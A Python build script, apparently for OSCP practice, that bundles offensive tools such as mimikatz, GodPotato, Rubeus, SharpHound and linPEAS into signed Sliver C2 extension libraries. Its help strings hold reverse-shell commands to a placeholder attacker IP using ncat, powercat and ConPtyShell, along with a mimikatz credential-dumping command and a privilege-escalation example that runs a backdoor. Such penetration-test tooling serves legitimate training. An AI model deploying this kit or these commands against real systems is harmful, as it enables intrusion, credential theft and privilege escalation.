#!/usr/bin/env python3
"""Build four signed Sliver extension packages from the local OSCP tool copies."""

import argparse
import base64
import json
from pathlib import Path
import subprocess
import tarfile
import zipfile


HERE = Path(__file__).resolve().parent
ROOT = HERE.parents[2]
REPO_URL = "https://github.com/dimasma0305/oscp-toolbox-extension"
WINDOWS_FILES = [
    "GodPotato-NET4.exe", "Invoke-ConPtyShell.ps1", "mimikatz.exe", "ncat.exe",
    "libeay32.dll", "ssleay32.dll", "powercat.ps1", "PowerUp.ps1",
    "PrintSpoofer64.exe", "PrivescCheck.ps1", "Rubeus.exe", "SharpDPAPI.exe",
    "SharpDPAPI.exe.config", "SharpGPOAbuse.exe", "CommandLine.dll",
    "SharpHound.exe", "SharpHound.exe.config", "Show-SnafflerColor.ps1",
    "Snaffler.exe", "winPEAS.bat", "winPEASany.exe",
]
# (command_name, entrypoint, help). Help shows in Sliver; args that start with
# a dash go after "--" as one quoted string, then read results with the
# matching *-output command (fast tools print inline automatically).
WIN_COMMANDS = [
    ("oscp-godpotato", "OsCpGodPotato", "GodPotato: SeImpersonate -> SYSTEM. Ex: oscp-godpotato -- '-cmd \"cmd /c whoami\"'"),
    ("oscp-mimikatz", "OsCpMimikatz", "Mimikatz. Ex: oscp-mimikatz -- '\"sekurlsa::logonpasswords\" exit'"),
    ("oscp-ncat", "OsCpNcat", "Ncat. Ex: oscp-ncat -- '<KALI_IP> <PORT> -e cmd.exe'"),
    ("oscp-printspoofer", "OsCpPrintSpoofer", "PrintSpoofer: SeImpersonate -> SYSTEM (non-interactive; runs in session cwd, no child output echoed). Ex: oscp-printspoofer -- '-c \".\\backdoor.exe\"'"),
    ("oscp-rubeus", "OsCpRubeus", "Rubeus Kerberos toolkit. Ex: oscp-rubeus -- 'triage'"),
    ("oscp-sharpdpapi", "OsCpSharpDPAPI", "SharpDPAPI. Ex: oscp-sharpdpapi -- 'triage'"),
    ("oscp-sharpgpoabuse", "OsCpSharpGPOAbuse", "SharpGPOAbuse. Ex: oscp-sharpgpoabuse -- '--help'"),
    ("oscp-sharphound", "OsCpSharpHound", "SharpHound AD collector. Ex: oscp-sharphound -- '-c All'"),
    ("oscp-snaffler", "OsCpSnaffler", "Snaffler share/cred hunter. Ex: oscp-snaffler -- '-s'"),
    ("oscp-winpeas", "OsCpWinPEAS", "winPEAS enum (backgrounds; read with oscp-tool-output). Ex: oscp-winpeas"),
    ("oscp-winpeas-bat", "OsCpWinPEASBat", "winPEAS .bat variant. Ex: oscp-winpeas-bat"),
    ("oscp-powerup", "OsCpPowerUp", "PowerUp privesc checks. Ex: oscp-powerup"),
    ("oscp-privesccheck", "OsCpPrivescCheck", "PrivescCheck. Ex: oscp-privesccheck"),
    ("oscp-conpty", "OsCpConPty", "ConPtyShell callback. Ex: oscp-conpty -- '<KALI_IP> <PORT>'"),
    ("oscp-powercat", "OsCpPowercat", "Powercat. Ex: oscp-powercat -- '-c <KALI_IP> -p <PORT> -e cmd'"),
    ("oscp-snaffler-color", "OsCpSnafflerColor", "Snaffler with color output. Ex: oscp-snaffler-color"),
    ("oscp-tool-output", "OsCpToolOutput", "Show a tool's output (defaults to the last tool run). Ex: oscp-tool-output [name]"),
    ("oscp-tool-status", "OsCpToolStatus", "Status of all tools (RUNNING/FINISHED). Ex: oscp-tool-status [name]"),
]
LINUX_COMMANDS = [
    ("oscp-linpeas", "OsCpLinPEAS", "linPEAS enum (backgrounds; read with oscp-linux-output). Ex: oscp-linpeas"),
    ("oscp-lse", "OsCpLSE", "linux-smart-enumeration. Ex: oscp-lse -- '-l1'"),
    ("oscp-pspy", "OsCpPspy", "pspy process snooping (runs until killed). Ex: oscp-pspy"),
    ("oscp-ligolo-agent", "OsCpLinuxLigolo", "Ligolo-ng agent -> your proxy. Ex: oscp-ligolo-agent -- '<KALI_IP>:<PORT>'"),
    ("oscp-linux-output", "OsCpLinuxOutput", "Show a tool's output (defaults to the last tool run). Ex: oscp-linux-output [name]"),
    ("oscp-linux-status", "OsCpLinuxStatus", "Status of all Linux tools. Ex: oscp-linux-status [name]"),
]
SIFT_COMMANDS = [
    ("oscp-sift", "OsCpSift", "Run Sift secret-scanner. Ex: oscp-sift -- '<args>' then oscp-sift-output"),
    ("oscp-sift-output", "OsCpSiftOutput", "Show Sift output (defaults to the last run)."),
    ("oscp-sift-status", "OsCpSiftStatus", "Show Sift status."),
]


def call(*argv):
    subprocess.run(argv, check=True)


def package_manifest(name, commands, filename, os_name):
    return {
        "name": name,
        "version": "1.0.6",
        "extension_author": "OSCP workspace",
        "original_author": "Third-party tool authors; see THIRD_PARTY.md",
        "repo_url": REPO_URL,
        "commands": [
            {
                "command_name": command,
                "help": chelp,
                "entrypoint": entrypoint,
                "files": [{"os": os_name, "arch": "amd64", "path": filename}],
                "arguments": [{"name": "args", "type": "string", "desc": "args", "optional": True}],
            }
            for command, entrypoint, chelp in commands
        ],
    }


def create_archive(out, base, manifest, binary):
    manifest_path = out / f"{base}.json"
    # Sliver stores the manifest in the Minisign trusted comment. Keep it
    # compact enough for Minisign's 4 KiB comment limit.
    manifest_path.write_text(json.dumps(manifest, separators=(",", ":")))
    target = out / f"{base}.tar.gz"
    with tarfile.open(target, "w:gz") as archive:
        archive.add(manifest_path, arcname="extension.json")
        archive.add(binary, arcname=binary.name)
        archive.add(HERE / "THIRD_PARTY.md", arcname="THIRD_PARTY.md")
    return target, manifest_path


def sign(target, manifest_path, key):
    comment = base64.b64encode(manifest_path.read_bytes()).decode()
    signature = target.with_suffix("").with_suffix(".minisig")
    call("minisign", "-S", "-W", "-s", str(key), "-m", str(target), "-x", str(signature), "-t", comment, "-q")
    return signature


def windows_core(tools, out):
    kit = out / "windows-target-kit.zip"
    with zipfile.ZipFile(kit, "w", zipfile.ZIP_DEFLATED, compresslevel=6) as archive:
        for name in WINDOWS_FILES:
            source = tools / name
            if not source.is_file():
                raise FileNotFoundError(source)
            archive.write(source, name)
        for source in sorted((HERE / "windows-wrappers").glob("*.ps1")):
            archive.write(source, source.name)
    resource = out / "windows.rc"
    resource.write_text(f'1 RCDATA "{kit.as_posix()}"\n')
    object_path = out / "windows.res.o"
    call("x86_64-w64-mingw32-windres", str(resource), "-O", "coff", "-o", str(object_path))
    dll = out / "windows-toolbox.dll"
    call("x86_64-w64-mingw32-gcc", "-std=c11", "-O2", "-shared", "-s", "-o", str(dll), str(HERE / "windows.c"), str(object_path))
    packages = []
    for name, commands in [("oscp-windows-tools-a", WIN_COMMANDS[:8]),
                           ("oscp-windows-tools-b", WIN_COMMANDS[8:])]:
        manifest = package_manifest(name, commands, dll.name, "windows")
        packages.append(create_archive(out, commands[0][0], manifest, dll))
    return packages


def linux_core(tools, out):
    kit = out / "linux-target-kit.tar.gz"
    with tarfile.open(kit, "w:gz") as archive:
        for name in ["linpeas.sh", "lse.sh", "pspy64"]:
            source = tools / "linux-oscp-kit" / name
            if not source.is_file():
                raise FileNotFoundError(source)
            archive.add(source, arcname=name)
        archive.add(tools / "ligolo-ng-0.9.2-linux" / "agent", arcname="ligolo-agent")
    assembly = out / "kit.S"
    assembly.write_text(
        ".section .rodata\n.global toolkit_start\n.global toolkit_end\n"
        f'toolkit_start:\n.incbin "{kit.as_posix()}"\ntoolkit_end:\n'
        '.section .note.GNU-stack,"",@progbits\n'
    )
    binary = out / "linux-toolbox.so"
    call("gcc", "-std=c11", "-O2", "-fPIC", "-shared", "-s", "-o", str(binary), str(HERE / "linux.c"), str(assembly))
    manifest = package_manifest("oscp-linux-tools", LINUX_COMMANDS, binary.name, "linux")
    return [create_archive(out, "oscp-linpeas", manifest, binary)]


def windows_sift(tools, out):
    source = tools / "sift.exe"
    if not source.is_file():
        raise FileNotFoundError(source)
    resource = out / "sift.rc"
    resource.write_text(f'1 RCDATA "{source.as_posix()}"\n')
    object_path = out / "sift.res.o"
    call("x86_64-w64-mingw32-windres", str(resource), "-O", "coff", "-o", str(object_path))
    dll = out / "sift-toolbox.dll"
    call("x86_64-w64-mingw32-gcc", "-std=c11", "-O2", "-shared", "-s", "-DTOOLBOX_SIFT", "-o", str(dll), str(HERE / "windows.c"), str(object_path))
    manifest = package_manifest("oscp-sift", SIFT_COMMANDS, dll.name, "windows")
    return [create_archive(out, "oscp-sift", manifest, dll)]


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--tools", type=Path, default=ROOT / "tools")
    parser.add_argument("--out", type=Path, default=HERE / "dist")
    parser.add_argument("--key", type=Path, help="minisign private key for signed release assets")
    parser.add_argument("--only", choices=["windows", "linux", "sift", "all"], default="all")
    args = parser.parse_args()
    args.out.mkdir(parents=True, exist_ok=True)
    builders = {"windows": windows_core, "linux": linux_core, "sift": windows_sift}
    for platform, builder in builders.items():
        if args.only != "all" and args.only != platform:
            continue
        for target, manifest in builder(args.tools, args.out):
            if args.key:
                sig = sign(target, manifest, args.key)
                print(f"Built and signed {target} ({target.stat().st_size:,} bytes), {sig}")
            else:
                print(f"Built unsigned {target} ({target.stat().st_size:,} bytes)")


if __name__ == "__main__":
    main()
